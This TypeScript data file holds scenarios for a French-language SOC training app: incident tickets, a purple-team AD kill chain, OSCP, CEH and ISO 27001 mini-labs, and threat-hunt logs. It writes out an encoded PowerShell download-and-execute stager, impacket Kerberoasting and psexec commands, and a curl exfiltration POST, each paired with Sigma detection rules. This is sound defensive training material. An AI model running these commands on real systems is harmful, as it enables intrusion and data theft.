import {
  IncidentTicketScenario,
  PurpleTeamScenario,
  OscpPrivescLabData,
  CehNmapLabData,
  IsoAuditLabData,
  ThreatHuntScenario
} from '../types/soc';

export const INCIDENT_TICKET_SCENARIOS: IncidentTicketScenario[] = [
  {
    id: 'tkt-l1-edr-ps',
    incidentCode: 'INC-2026-0714',
    title: 'Escalade L1 → L2 : Macro Office, PowerShell Base64 & C2',
    audience: 'Escalade SOC L2',
    rawCaseContext:
      'À 10h14 UTC, l’EDR remonte une exécution PowerShell encodée lancée par WINWORD.EXE sur le poste WKS-COMPTA-19 (utilisateur s.martin). Le stager contacte http://185.220.101.42/a.ps1 sur le port 80. Vous venez d’isoler le poste sur l’EDR et devez rédiger un ticket d’escalade irréprochable pour l’analyste L2.',
    rawEvidenceLines: [
      '2026-05-14 10:14:02 UTC | Host: WKS-COMPTA-19 (10.10.30.19) | User: BASTION\\s.martin',
      'Parent: WINWORD.EXE (Facture_Urgente.docm) -> Child: powershell.exe -nop -w hidden -enc ...',
      'Payload décodé : iex (iwr http://185.220.101.42/a.ps1)',
      'Action déjà prise par L1 : Isolation réseau EDR activée à 10h19 UTC.'
    ],
    expectedSeverity: 'CRITICAL',
    expectedAssets: ['WKS-COMPTA-19', 's.martin'],
    expectedDefangedIocs: ['185[.]220[.]101[.]42', 'hxxp://185[.]220[.]101[.]42'],
    requiredCriteria: [
      {
        id: 'crit-who-what',
        label: 'Chronologie 5W (heure UTC, utilisateur, vecteur WINWORD → PowerShell)',
        patterns: ['winword', 'powershell', '10h14', '10:14']
      },
      {
        id: 'crit-containment',
        label: 'Action de confinement immédiat mentionnée (isolation EDR / blocage C2)',
        patterns: ['isol', 'confin', 'bloqu']
      },
      {
        id: 'crit-reco',
        label: 'Recommandations L2 (reset mot de passe, purge mail, chasse IOC / forensique)',
        patterns: ['reset', 'mot de passe', 'purg', 'chass', 'forens', 'révoq']
      }
    ],
    modelReportMarkdown: `# Rapport d'Escalade SOC L1 → L2 — INC-2026-0714

- **Sévérité** : CRITIQUE (P1)
- **Actifs & Comptes impactés** : \`WKS-COMPTA-19\` (10.10.30.19), compte \`BASTION\\s.martin\`
- **Technique MITRE ATT&CK** : T1566.001 (Spearphishing Attachment) → T1059.001 (PowerShell)

## Chronologie (5W)
- **10:14 UTC** : Ouverture de \`Facture_Urgente.docm\` par \`s.martin\` déclenchant \`WINWORD.EXE -> powershell.exe -nop -w hidden -enc\`.
- **10:15 UTC** : Requête sortante vers \`hxxp://185[.]220[.]101[.]42/a.ps1\`.
- **10:19 UTC** : Isolation réseau EDR déclenchée par le SOC L1.

## IOC Défangés
- IP C2 : \`185[.]220[.]101[.]42\`
- URL stager : \`hxxp://185[.]220[.]101[.]42/a.ps1\`
- Fichier vecteur : \`Facture_Urgente.docm\`

## Actions de Confinement & Recommandations L2
1. Poste \`WKS-COMPTA-19\` déjà isolé sur l'EDR.
2. Bloquer \`185[.]220[.]101[.]42\` sur le pare-feu/proxy et chasser rétroactivement les connexions sur 7 jours.
3. Révoquer les sessions Active Directory / Entra ID de \`s.martin\` et réinitialiser son mot de passe.
4. Purger le mail vecteur sur la messagerie d'entreprise.`,
    mentorDebrief:
      'Un ticket L1 propre fait gagner 30 minutes à l’équipe L2 : sévérité exacte, chronologie horodatée en UTC, IOC défangés et distinction claire entre ce qui est déjà confiné et ce qui reste à faire.'
  },
  {
    id: 'tkt-rssi-m365-aitm',
    incidentCode: 'INC-2026-0822',
    title: 'Note de Synthèse RSSI : Compromission M365 AiTM & Règle Exchange',
    audience: 'Briefing RSSI / Direction',
    rawCaseContext:
      'Le compte commercial n.garnier@bastion-corp.fr a été compromis via un proxy phishing AiTM à 09h17 UTC depuis 185.107.56.201 (Amsterdam). L’attaquant a créé la règle Exchange "AutoArchive" transférant les mails contenant "RIB" et "Facture" vers ext-drop@proton-mail-box.org. Le RSSI attend une synthèse factuelle pour décider de la notification CNIL et informer la Finance.',
    rawEvidenceLines: [
      '2026-05-14 09:17 UTC | Entra ID SigninLogs | User: n.garnier@bastion-corp.fr | IP: 185.107.56.201 (NL)',
      '2026-05-14 09:19 UTC | Exchange New-InboxRule "AutoArchive" -> Forward ext-drop@proton-mail-box.org',
      'Risque métier : détournement de factures / fraude au président (BEC) et exposition de données clients.'
    ],
    expectedSeverity: 'HIGH',
    expectedAssets: ['n.garnier', 'AutoArchive'],
    expectedDefangedIocs: ['185[.]107[.]56[.]201', 'proton-mail-box[.]org'],
    requiredCriteria: [
      {
        id: 'crit-impact',
        label: 'Impact métier expliqué (fraude RIB/factures, confidentialité, CNIL/RGPD)',
        patterns: ['rib', 'factur', 'cnil', 'rgpd', 'fraude', 'client']
      },
      {
        id: 'crit-token',
        label: 'Révocation des sessions/Refresh Tokens + suppression règle AutoArchive',
        patterns: ['révoq', 'token', 'session', 'autoarchive', 'supprim']
      },
      {
        id: 'crit-durcissement',
        label: 'Recommandation long terme (FIDO2/Passkey, blocage transfert externe)',
        patterns: ['fido', 'passkey', 'mfa', 'transfert', 'conditionnel']
      }
    ],
    modelReportMarkdown: `# Note de Synthèse RSSI — INC-2026-0822

- **Sévérité** : ÉLEVÉE (P2 — Risque BEC & Confidentialité)
- **Compte impacté** : \`n.garnier@bastion-corp.fr\` (Service Commercial)
- **Vecteur** : Vol de session Microsoft 365 (AiTM — MITRE T1539)

## Faits & Impact Métier
- À **09:17 UTC**, une connexion frauduleuse depuis \`185[.]107[.]56[.]201\` a rejoué la session de \`n.garnier\`.
- À **09:19 UTC**, la règle Exchange \`AutoArchive\` a été créée pour transférer automatiquement les factures et RIB vers \`ext-drop@proton-mail-box[.]org\`.
- **Risque** : tentative de fraude au virement (BEC) et fuite potentielle de données clients (évaluation DPO/CNIL 72h recommandée).

## Confinement & Remédiation
1. Révocation immédiate des Refresh Tokens Entra ID et réinitialisation du mot de passe.
2. Suppression de la règle \`AutoArchive\` et audit des mails envoyés/transférés sur la fenêtre d'exposition.
3. Alerte préventive adressée au service Finance.
4. Déploiement progressif d'une MFA résistante au phishing (FIDO2 / Passkeys) et interdiction globale du transfert automatique externe Exchange.`,
    mentorDebrief:
      'Pour un RSSI, évitez le jargon brut non contextualisé : reliez toujours les faits techniques à l’impact métier (fraude au virement, délai RGPD 72h) et proposez des mesures durables.'
  }
];

export const PURPLE_TEAM_SCENARIOS: PurpleTeamScenario[] = [
  {
    id: 'purple-ad-killchain',
    title: 'Kill Chain Active Directory : Du Phishing à l’Exfiltration',
    subtitle:
      'Rejouez 4 étapes d’une intrusion complète en observant côte à côte la commande offensive (OSCP/CEH) et sa trace exacte côté Blue Team + règle Sigma.',
    targetCerts: ['OSCP', 'CEH', 'SOC L2'],
    steps: [
      {
        stepNumber: 1,
        stage: 'Exécution Initiale',
        mitreId: 'T1059.001',
        mitreName: 'PowerShell Encoded Stager',
        redTeamTool: 'PowerShell + Macro VBA',
        redTeamCommand:
          'powershell.exe -NoP -NonI -W Hidden -Enc aWV4IChpd3IgaHR0cDovLzE4NS4yMjAuMTAxLjQyL2EucHMxKQ==',
        redTeamIntent:
          'Contourner l’attention visuelle de la victime (-W Hidden) et les filtres simples par chaînes de caractères en encodant le téléchargeur en Base64.',
        blueTeamSource: 'Sysmon Event ID 1 (ProcessCreate) + PowerShell Event ID 4104',
        blueTeamLog:
          'EventID=1 Image=C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe ParentImage=C:\\Program Files\\Microsoft Office\\WINWORD.EXE CommandLine="powershell.exe -NoP -NonI -W Hidden -Enc ..."',
        sigmaRule: `title: Office Spawning Encoded PowerShell
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith:
      - '\\WINWORD.EXE'
      - '\\EXCEL.EXE'
    Image|endswith: '\\powershell.exe'
    CommandLine|contains:
      - '-enc'
      - '-EncodedCommand'
  condition: selection`,
        defenseCheckQuestion:
          'Quel journal Windows supplémentaire permet de lire le contenu DÉCODÉ d’un script PowerShell même s’il était obfusqué en Base64 ?',
        defenseCheckOptions: [
          'PowerShell Script Block Logging (Event ID 4104)',
          'DHCP Server Operational Log',
          'PrintService Admin Log',
          'Windows Time Service Log'
        ],
        defenseCheckCorrectIndex: 0,
        defenseCheckExplanation:
          'Script Block Logging (Event ID 4104) enregistre le code désobfusqué juste avant son exécution par le moteur PowerShell.'
      },
      {
        stepNumber: 2,
        stage: 'Accès aux Identifiants',
        mitreId: 'T1558.003',
        mitreName: 'Kerberoasting',
        redTeamTool: 'Impacket GetUserSPNs / Rubeus',
        redTeamCommand:
          'impacket-GetUserSPNs bastion.local/s.martin:Pass2026! -dc-ip 10.10.1.10 -request -outputfile hashes.kerb',
        redTeamIntent:
          'Demander légitimement des tickets TGS pour les comptes de service possédant un SPN, en privilégiant RC4 (0x17) afin de casser le mot de passe hors ligne avec Hashcat.',
        blueTeamSource: 'Windows Security Event ID 4769 (DC-PAR-01)',
        blueTeamLog:
          'EventID=4769 TargetUserName=s.martin@BASTION.LOCAL ServiceName=MSSQLSvc/srv-sql-01 TicketEncryptionType=0x17 IpAddress=10.10.30.19',
        sigmaRule: `title: Potential Kerberoasting Activity (RC4 TGS)
logsource:
  product: windows
  service: security
detection:
  selection:
    EventID: 4769
    TicketEncryptionType: '0x17'
  filter_machine:
    TargetUserName|endswith: '$'
  condition: selection and not filter_machine`,
        defenseCheckQuestion:
          'Quelle mesure architecturale Active Directory neutralise le plus efficacement le Kerberoasting ?',
        defenseCheckOptions: [
          'Migrer les comptes de service vers des gMSA avec mots de passe aléatoires longs et AES256',
          'Raccourcir les mots de passe à 8 caractères',
          'Ajouter tous les SPN dans Domain Admins',
          'Désactiver l’audit Kerberos sur les contrôleurs de domaine'
        ],
        defenseCheckCorrectIndex: 0,
        defenseCheckExplanation:
          'Les gMSA génèrent automatiquement des secrets de 120 caractères renouvelés sans intervention humaine, rendant le cassage hors ligne impraticable.'
      },
      {
        stepNumber: 3,
        stage: 'Mouvement Latéral',
        mitreId: 'T1021.002',
        mitreName: 'SMB / Admin Shares (PsExec)',
        redTeamTool: 'Impacket psexec / Sysinternals PsExec',
        redTeamCommand:
          'impacket-psexec bastion.local/svc_sql_prod:SqlAdm!2026@10.10.20.45 cmd.exe',
        redTeamIntent:
          'Déposer un exécutable de service temporaire sur le partage ADMIN$ via SMB (445/TCP) puis créer et démarrer un service distant pour obtenir un shell SYSTEM.',
        blueTeamSource: 'Windows Security Event ID 5145 (Partage ADMIN$) + System Event ID 7045 (Service installé)',
        blueTeamLog:
          'EventID=7045 ServiceName=PSEXESVC ImagePath=%SystemRoot%\\PSEXESVC.exe ServiceType=user mode service | EventID=5145 ShareName=\\\\*\\ADMIN$ SubjectUserName=svc_sql_prod',
        sigmaRule: `title: Remote Service Creation via PsExec / Impacket
logsource:
  product: windows
  service: system
detection:
  selection:
    EventID: 7045
    ImagePath|contains:
      - 'ADMIN$'
      - 'PSEXESVC'
      - 'cmd.exe /c'
  condition: selection`,
        defenseCheckQuestion:
          'Quel couple d’événements confirme l’installation d’un service distant typique de PsExec ?',
        defenseCheckOptions: [
          'Event ID 5145 (accès partage ADMIN$) + Event ID 7045 (installation d’un nouveau service)',
          'Event ID 4625 uniquement',
          'Event ID 4720 (création utilisateur)',
          'Event ID 4634 (logoff)'
        ],
        defenseCheckCorrectIndex: 0,
        defenseCheckExplanation:
          'PsExec copie son binaire sur ADMIN$ (5145) puis enregistre un service Windows (7045).'
      },
      {
        stepNumber: 4,
        stage: 'Exfiltration',
        mitreId: 'T1048.003',
        mitreName: 'Exfiltration over DNS / HTTP',
        redTeamTool: 'Script Python / DNSCat2',
        redTeamCommand:
          'curl -s -X POST http://cdn-update-metrics.top/gate/upload.php -H "X-File: clients_2026.zip" --data-binary @/tmp/clients_2026.zip',
        redTeamIntent:
          'Sortir discrètement l’archive compressée via le port 80/443 généralement autorisé en sortie vers un domaine fraîchement enregistré imitant un CDN.',
        blueTeamSource: 'Proxy HTTP / Firewall Sortant + DNS Logs',
        blueTeamLog:
          'POST http://cdn-update-metrics.top/gate/upload.php bytes_out=48210000 user_agent="curl/8.4.0" domain_age_days=4 src_ip=10.10.20.45',
        sigmaRule: `title: Suspicious Large HTTP POST to Newly Registered Domain
logsource:
  category: proxy
detection:
  selection:
    c-method: 'POST'
    cs-user-agent|contains:
      - 'curl'
      - 'python-requests'
      - 'BeaconAgent'
  condition: selection`,
        defenseCheckQuestion:
          'Quel indicateur contextuel proxy permet de repérer rapidement cette exfiltration sur un serveur SQL ?',
        defenseCheckOptions: [
          'Un serveur de base de données ne devrait avoir aucun trafic HTTP POST sortant vers un domaine externe récent (egress filtering)',
          'Le serveur utilise TCP au lieu de UDP',
          'Le nom du fichier contient des chiffres',
          'La requête HTTP renvoie le code 200'
        ],
        defenseCheckCorrectIndex: 0,
        defenseCheckExplanation:
          'Le filtrage strict des flux sortants (egress filtering) sur les serveurs critiques coupe net la majorité des C2 et exfiltrations.'
      }
    ]
  }
];

export const OSCP_PRIVESC_LAB: OscpPrivescLabData = {
  id: 'certlab-oscp-privesc',
  certBadge: 'OSCP / OSCP+ (PEN-200) · Pratique Linux',
  title: 'Mini-Labo OSCP / OSCP+ : Énumération & Élévation de Privilèges Linux',
  brief:
    'Vous disposez d’un shell initial en tant que www-data sur web-stage (10.10.11.42). Énumérez le système méthodiquement, identifiez la mauvaise configuration root, exploitez-la pour lire /root/proof.txt puis sélectionnez la remédiation Blue Team.',
  hostname: 'web-stage',
  username: 'www-data',
  commandsHint: ['id', 'sudo -l', 'find / -perm -4000 -type f 2>/dev/null', 'cat /etc/crontab', 'ls -la /opt/backup.sh'],
  commands: {
    help: 'Commandes : id, sudo -l, find / -perm -4000 -type f 2>/dev/null, cat /etc/crontab, ls -la /opt/backup.sh, cat /opt/backup.sh',
    id: 'uid=33(www-data) gid=33(www-data) groups=33(www-data)',
    'sudo -l':
      'Matching Defaults entries for www-data on web-stage:\n    env_reset, mail_badpass\n\nUser www-data may run the following commands on web-stage:\n    (root) NOPASSWD: /usr/bin/find',
    'find / -perm -4000 -type f 2>/dev/null':
      '/usr/bin/passwd\n/usr/bin/su\n/usr/bin/sudo\n/usr/bin/chsh',
    'cat /etc/crontab':
      '# /etc/crontab\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n*/10 * * * * root /opt/backup.sh',
    'ls -la /opt/backup.sh': '-rwxr-xr-x 1 root root 142 May 10 08:00 /opt/backup.sh',
    'cat /opt/backup.sh': '#!/bin/bash\ntar -czf /var/backups/www.tar.gz /var/www/html'
  },
  exploitPatterns: [
    {
      match: 'sudo /usr/bin/find',
      output:
        'uid=0(root) gid=0(root) groups=0(root)\n# cat /root/proof.txt\nOSCP{GTF0B1NS_F1ND_SUD0_R00T_2026}'
    },
    {
      match: 'sudo find',
      output:
        'uid=0(root) gid=0(root) groups=0(root)\n# cat /root/proof.txt\nOSCP{GTF0B1NS_F1ND_SUD0_R00T_2026}'
    }
  ],
  expectedFlag: 'OSCP{GTF0B1NS_F1ND_SUD0_R00T_2026}',
  expectedVector: ['sudo find', 'find', 'gtfobins', 'nopasswd'],
  remediationQuestion: {
    prompt: 'Comment le responsable système / Blue Team doit-il corriger définitivement cette faille ?',
    options: [
      'Retirer /usr/bin/find de /etc/sudoers pour www-data et appliquer le principe du moindre privilège',
      'Ajouter chmod 777 /opt/backup.sh',
      'Donner ALL=(ALL) NOPASSWD: ALL à www-data',
      'Supprimer le journal /var/log/auth.log'
    ],
    correctIndex: 0,
    explanation:
      'Aucun compte applicatif web (www-data) ne doit disposer de droits sudo NOPASSWD sur un binaire capable d’exécuter des commandes arbitraires (-exec).'
  }
};

export const CEH_NMAP_LAB: CehNmapLabData = {
  id: 'certlab-ceh-nmap',
  certBadge: 'CEH v13 · Reconnaissance & Scanning',
  title: 'Mini-Labo CEH : Interprétation d’un Scan Nmap & Priorisation',
  brief:
    'Analysez cette sortie réelle Nmap obtenue lors d’un audit autorisé sur le serveur DMZ 192.168.56.105. Classez le niveau de criticité de chaque service découvert puis répondez aux questions techniques CEH.',
  scanCommand: 'nmap -sS -sV -O -p- --min-rate 1000 192.168.56.105',
  rawNmapOutput: `Starting Nmap 7.95 ( https://nmap.org )
Nmap scan report for srv-dmz-app.bastion.local (192.168.56.105)
Host is up (0.0041s latency).
Not shown: 65530 closed tcp ports (reset)
PORT     STATE SERVICE     VERSION
22/tcp   open  ssh         OpenSSH 9.2p1 Debian (protocol 2.0)
443/tcp  open  ssl/http    nginx 1.24.0 (TLS 1.3 only)
445/tcp  open  netbios-ssn Samba smbd 4.3.11 (SMBv1 enabled, anonymous share: \\\\BACKUPS)
3306/tcp open  mysql       MySQL 8.0.35 (exposed on 0.0.0.0)
6379/tcp open  redis       Redis key-value store 7.0.11 (NO AUTHENTICATION required)
OS details: Linux 6.1 (Debian 12)`,
  findings: [
    {
      id: 'nmap-6379',
      portLabel: '6379/tcp (Redis sans authentification)',
      service: 'Redis 7.0.11 — NO AUTH',
      correctRisk: 'CRITIQUE',
      rationale:
        'Un Redis exposé sans mot de passe permet l’écriture arbitraire de clé SSH ou crontab (RCE quasi immédiate).'
    },
    {
      id: 'nmap-445',
      portLabel: '445/tcp (Samba SMBv1 + partage anonyme)',
      service: 'Samba 4.3.11 — SMBv1 + \\\\BACKUPS',
      correctRisk: 'CRITIQUE',
      rationale:
        'SMBv1 exposé en DMZ avec partage anonyme divulgue des sauvegardes et ouvre la voie aux exploits SMB.'
    },
    {
      id: 'nmap-3306',
      portLabel: '3306/tcp (MySQL bind 0.0.0.0)',
      service: 'MySQL 8.0.35 exposé réseau',
      correctRisk: 'MOYEN',
      rationale:
        'Une base de données ne doit écouter que sur 127.0.0.1 ou un VLAN privé isolé, jamais sur 0.0.0.0 en DMZ.'
    },
    {
      id: 'nmap-443',
      portLabel: '443/tcp (Nginx 1.24 TLS 1.3)',
      service: 'HTTPS moderne attendu en DMZ',
      correctRisk: 'FAIBLE',
      rationale:
        'Port web chiffré moderne légitime pour un serveur applicatif DMZ (à maintenir à jour et surveillé par WAF).'
    }
  ],
  questions: [
    {
      id: 'ceh-lab-q1',
      prompt: 'Que fait précisément l’option -sS utilisée dans cette commande Nmap ?',
      options: [
        'TCP SYN Scan (half-open) : envoie SYN, observe SYN/ACK puis coupe avec RST sans finir le handshake',
        'Scan UDP uniquement sur le top 100',
        'Scan passif sans envoyer aucun paquet',
        'Brute-force automatique des mots de passe SSH'
      ],
      correctIndex: 0,
      explanation: '-sS réalise un scan SYN furtif/rapide nécessitant les privilèges root/raw sockets.'
    },
    {
      id: 'ceh-lab-q2',
      prompt: 'Parmi les services découverts, quel port permet le plus souvent à un attaquant d’écrire directement sa clé publique SSH sur le serveur ?',
      options: ['6379/tcp (Redis sans authentification)', '443/tcp (Nginx TLS 1.3)', '22/tcp (OpenSSH 9.2)', 'Aucun'],
      correctIndex: 0,
      explanation: 'Via CONFIG SET dir /root/.ssh et SAVE sur un Redis sans mot de passe, un attaquant peut déposer une clé SSH.'
    }
  ]
};

export const ISO_AUDIT_LAB: IsoAuditLabData = {
  id: 'certlab-iso27001-soa',
  certBadge: 'ISO/IEC 27001:2022 + Amd 1:2024 · Lead Auditor / Implementer',
  title: 'Mini-Labo ISO 27001 : Audit de SoA, Amd 1:2024 & Non-Conformités',
  brief:
    'Vous conduisez un audit blanc ISO/IEC 27001:2022 (+ Amendement 1:2024) pour Bastion FinTech (85 collaborateurs, hébergé sur AWS). Pour chacun des 5 constats relevés sur le terrain, qualifiez précisément le constat d’audit.',
  organizationContext:
    'Périmètre certifié : Plateforme SaaS de paiement hébergée sur AWS eu-west-3 + bureaux de Paris. Référentiel : ISO/IEC 27001:2022 + Amd 1:2024.',
  auditItems: [
    {
      id: 'iso-a1',
      title: 'Exclusion de la mesure A.5.23 (Sécurité des services Cloud) dans la SoA',
      evidence:
        'Dans la Déclaration d’Applicabilité (SoA), l’entreprise a marqué A.5.23 comme « Non applicable » alors que 100 % de sa production tourne sur AWS.',
      referenceControl: 'Clause 6.1.3 d) & Annexe A.5.23',
      expectedVerdict: 'NC Majeure',
      explanation:
        'Exclure sans justification valable une mesure directement liée au cœur du périmètre AWS constitue une défaillance systémique du SMSI (NC Majeure).'
    },
    {
      id: 'iso-a2',
      title: 'Absence totale d’audit interne et de revue de direction depuis 18 mois',
      evidence:
        'Aucun rapport d’audit interne (Clause 9.2) ni compte-rendu de revue de direction (Clause 9.3) n’existe avant l’audit de certification Stage 2.',
      referenceControl: 'Clauses 9.2 & 9.3',
      expectedVerdict: 'NC Majeure',
      explanation:
        'Les clauses 9.2 et 9.3 sont des piliers obligatoires du pilotage PDCA ; leur absence totale empêche la certification (NC Majeure).'
    },
    {
      id: 'iso-a3',
      title: 'Un seul nouvel arrivant sur 24 n’a pas encore signé la charte IT à J+5',
      evidence:
        'Le processus d’onboarding RH fonctionne sur 23 dossiers sur 24 contrôlés ; un dossier stagiaire arrivé 5 jours plus tôt attend la signature de la charte.',
      referenceControl: 'Annexe A.6.2 (Conditions d’emploi)',
      expectedVerdict: 'NC Mineure',
      explanation:
        'Écart isolé et ponctuel qui ne remet pas en cause l’efficacité globale du processus : qualification en Non-Conformité Mineure.'
    },
    {
      id: 'iso-a4',
      title: 'Veille menaces (Threat Intelligence) active et documentée',
      evidence:
        'Abonnement CERT-FR/ANSSI, revue hebdomadaire tracée dans les tickets SOC et mise à jour mensuelle des règles SIEM.',
      referenceControl: 'Annexe A.5.7 (Threat Intelligence)',
      expectedVerdict: 'Conforme',
      explanation:
        'Les preuves objectives démontrent la mise en œuvre opérationnelle et régulière de la mesure A.5.7.'
    },
    {
      id: 'iso-a5',
      title: 'Enjeux climatiques (Amendement 1:2024) absents de l’analyse de contexte 4.1 / 4.2',
      evidence:
        'Le document de contexte du SMSI et le registre des parties intéressées datent de 2023 : aucune évaluation de la pertinence des risques climatiques (disponibilité datacenters, aléas physiques, fournisseurs) n’a été réalisée.',
      referenceControl: 'Clauses 4.1 & 4.2 (ISO/IEC 27001:2022/Amd 1:2024)',
      expectedVerdict: 'NC Mineure',
      explanation:
        'L’Amendement 1:2024 est d’application obligatoire immédiate. Un oubli documentaire ponctuel sur un SMSI par ailleurs piloté est qualifié en NC Mineure (exigeant une mise à jour tracée de 4.1 et 4.2).'
    }
  ]
};

export const THREAT_HUNT_SCENARIOS: ThreatHuntScenario[] = [
  {
    id: 'hunt-01-beaconing',
    title: 'Chasse #01 : Persistance silencieuse & Beaconing DNS/HTTPS (Zéro Alerte SIEM)',
    difficulty: 'SOC L1/L2',
    timeframe: 'Fenêtre 01h00 – 05h00 UTC · 14 événements bruts multi-sources',
    brief:
      'Aucune alerte SIEM ne s’est déclenchée cette nuit. Pourtant, notre Threat Intel signale qu’un groupe ciblant notre secteur utilise des tâches planifiées Windows + des requêtes HTTPS/DNS périodiques discrètes. Formulez votre hypothèse MITRE, fouillez les logs bruts sans indice visuel et identifiez l’hôte compromis + l’IOC C2.',
    hypotheses: [
      {
        id: 'hyp-c2-sched',
        mitreId: 'T1053.005 + T1071',
        title: 'Persistance via tâche planifiée discrète + Beaconing C2 périodique',
        description: 'Rechercher schtasks / Sysmon 1 suspect couplé à des requêtes DNS/Proxy régulières hors heures ouvrées.',
        isCorrect: true
      },
      {
        id: 'hyp-ddos',
        mitreId: 'T1498',
        title: 'Attaque DDoS volumétrique UDP sur la passerelle',
        description: 'Rechercher une saturation de bande passante entrante.',
        isCorrect: false
      },
      {
        id: 'hyp-usb',
        mitreId: 'T1091',
        title: 'Infection physique par clé USB sur un contrôleur de domaine',
        description: 'Rechercher un montage de périphérique amovible physique.',
        isCorrect: false
      }
    ],
    logs: [
      {
        id: 'h1-01',
        timestamp: '01:04:12',
        source: 'Auth',
        host: 'DC-PAR-01',
        user: 'svc_backup',
        summary: '4624 Logon Type 3 — Sauvegarde nocturne planifiée',
        raw: 'EventID=4624 Account=svc_backup LogonType=3 SrcIP=10.10.5.30 Status=Success'
      },
      {
        id: 'h1-02',
        timestamp: '01:12:40',
        source: 'Proxy',
        host: 'WKS-DEV-04',
        user: 'l.petit',
        summary: 'GET https://registry.npmjs.org/vite/-/vite-6.2.0.tgz (200)',
        raw: 'Method=GET Host=registry.npmjs.org Status=200 Bytes=1420000 UA=npm/10.8'
      },
      {
        id: 'h1-03',
        timestamp: '01:30:00',
        source: 'DNS',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'Query A sync-metrics-eu.info -> 194.26.135.72',
        raw: 'QName=sync-metrics-eu.info QType=A Answer=194.26.135.72 TTL=60',
        isMalicious: true
      },
      {
        id: 'h1-04',
        timestamp: '01:30:02',
        source: 'Proxy',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'POST https://sync-metrics-eu.info/v2/health (200 · 412 bytes)',
        raw: 'Method=POST Host=sync-metrics-eu.info URI=/v2/health BytesOut=412 UA=Mozilla/5.0 (compatible; MSIE 9.0)',
        isMalicious: true
      },
      {
        id: 'h1-05',
        timestamp: '01:44:19',
        source: 'Sysmon',
        host: 'WKS-COMPTA-02',
        user: 'm.roux',
        summary: 'EventID=1 GoogleUpdate.exe --ua',
        raw: 'Parent=services.exe Image=C:\\Program Files\\Google\\Update\\GoogleUpdate.exe'
      },
      {
        id: 'h1-06',
        timestamp: '02:00:00',
        source: 'Sysmon',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'EventID=1 svchost.exe -> rundll32.exe C:\\ProgramData\\Cache\\netdiag.dll,Init',
        raw: 'EventID=1 Parent=svchost.exe (-k netsvcs -p -s Schedule) Image=rundll32.exe Cmd="rundll32.exe C:\\ProgramData\\Cache\\netdiag.dll,Init" Signed=false',
        isMalicious: true
      },
      {
        id: 'h1-07',
        timestamp: '02:00:03',
        source: 'Proxy',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'POST https://sync-metrics-eu.info/v2/health (200 · 412 bytes)',
        raw: 'Method=POST Host=sync-metrics-eu.info URI=/v2/health BytesOut=412 UA=Mozilla/5.0 (compatible; MSIE 9.0)',
        isMalicious: true
      },
      {
        id: 'h1-08',
        timestamp: '02:15:09',
        source: 'CloudTrail',
        host: 'aws-prod',
        user: 'terraform-ci',
        summary: 'DescribeInstances (eu-west-3)',
        raw: 'eventName=DescribeInstances userIdentity=terraform-ci sourceIP=195.154.10.22'
      },
      {
        id: 'h1-09',
        timestamp: '02:30:01',
        source: 'DNS',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'Query A sync-metrics-eu.info -> 194.26.135.72',
        raw: 'QName=sync-metrics-eu.info QType=A Answer=194.26.135.72 TTL=60',
        isMalicious: true
      },
      {
        id: 'h1-10',
        timestamp: '02:30:03',
        source: 'Proxy',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'POST https://sync-metrics-eu.info/v2/health (200 · 412 bytes)',
        raw: 'Method=POST Host=sync-metrics-eu.info URI=/v2/health BytesOut=412 UA=Mozilla/5.0 (compatible; MSIE 9.0)',
        isMalicious: true
      },
      {
        id: 'h1-11',
        timestamp: '02:48:55',
        source: 'DNS',
        host: 'WKS-RH-09',
        user: 'c.lefevre',
        summary: 'Query A outlook.office365.com',
        raw: 'QName=outlook.office365.com QType=A Answer=52.97.144.2'
      },
      {
        id: 'h1-12',
        timestamp: '03:00:01',
        source: 'Proxy',
        host: 'SRV-ERP-03',
        user: 'SYSTEM',
        summary: 'POST https://sync-metrics-eu.info/v2/health (200 · 412 bytes)',
        raw: 'Method=POST Host=sync-metrics-eu.info URI=/v2/health BytesOut=412 UA=Mozilla/5.0 (compatible; MSIE 9.0)',
        isMalicious: true
      }
    ],
    expectedHost: 'SRV-ERP-03',
    expectedIndicators: ['sync-metrics-eu.info', 'sync-metrics-eu[.]info', '194.26.135.72', 'netdiag.dll'],
    mentorDebrief:
      'Chasse réussie ! Vous avez repéré le motif typique d’un beacon bas-bruit : une DLL non signée (netdiag.dll) lancée par le Planificateur de tâches (svchost -s Schedule) contactant sync-metrics-eu.info exactement toutes les 30 minutes avec un vieux User-Agent MSIE 9.0.'
  },
  {
    id: 'hunt-02-cloud-shadow',
    title: 'Chasse #02 : Compte Fantôme & Exfiltration S3 discrète dans AWS',
    difficulty: 'SOC L2',
    timeframe: 'Fenêtre 19h00 – 23h30 UTC · Logs CloudTrail & Auth mixtes',
    brief:
      'Aucune alerte GuardDuty n’a sonné car l’attaquant utilise un VPN résidentiel français et des appels légitimes en apparence. Chassez la création de rôle / politique de confiance anormale (AssumeRole externe) dans les logs CloudTrail.',
    hypotheses: [
      {
        id: 'hyp-iam-trust',
        mitreId: 'T1098 + T1537',
        title: 'Modification de Trust Policy IAM pour accès cross-account non autorisé',
        description: 'Rechercher UpdateAssumeRolePolicy et AssumeRole depuis un compte AWS inconnu suivis de téléchargements S3.',
        isCorrect: true
      },
      {
        id: 'hyp-sqli',
        mitreId: 'T1190',
        title: 'Injection SQL sur le portail RH interne',
        description: 'Rechercher des requêtes UNION SELECT dans les logs WAF.',
        isCorrect: false
      }
    ],
    logs: [
      {
        id: 'h2-01',
        timestamp: '19:14:02',
        source: 'CloudTrail',
        host: 'aws-prod',
        user: 'devops-pipeline',
        summary: 'ListBuckets (eu-west-3) — Inventaire routinier',
        raw: 'eventName=ListBuckets userIdentity=devops-pipeline sourceIP=52.47.120.14'
      },
      {
        id: 'h2-02',
        timestamp: '20:05:18',
        source: 'CloudTrail',
        host: 'aws-prod',
        user: 'a.moreau-admin',
        summary: 'UpdateAssumeRolePolicy on role ProdDataReadRole',
        raw: 'eventName=UpdateAssumeRolePolicy roleName=ProdDataReadRole addedPrincipal=arn:aws:iam::998877665544:root sourceIP=88.120.44.19',
        isMalicious: true
      },
      {
        id: 'h2-03',
        timestamp: '20:11:44',
        source: 'Auth',
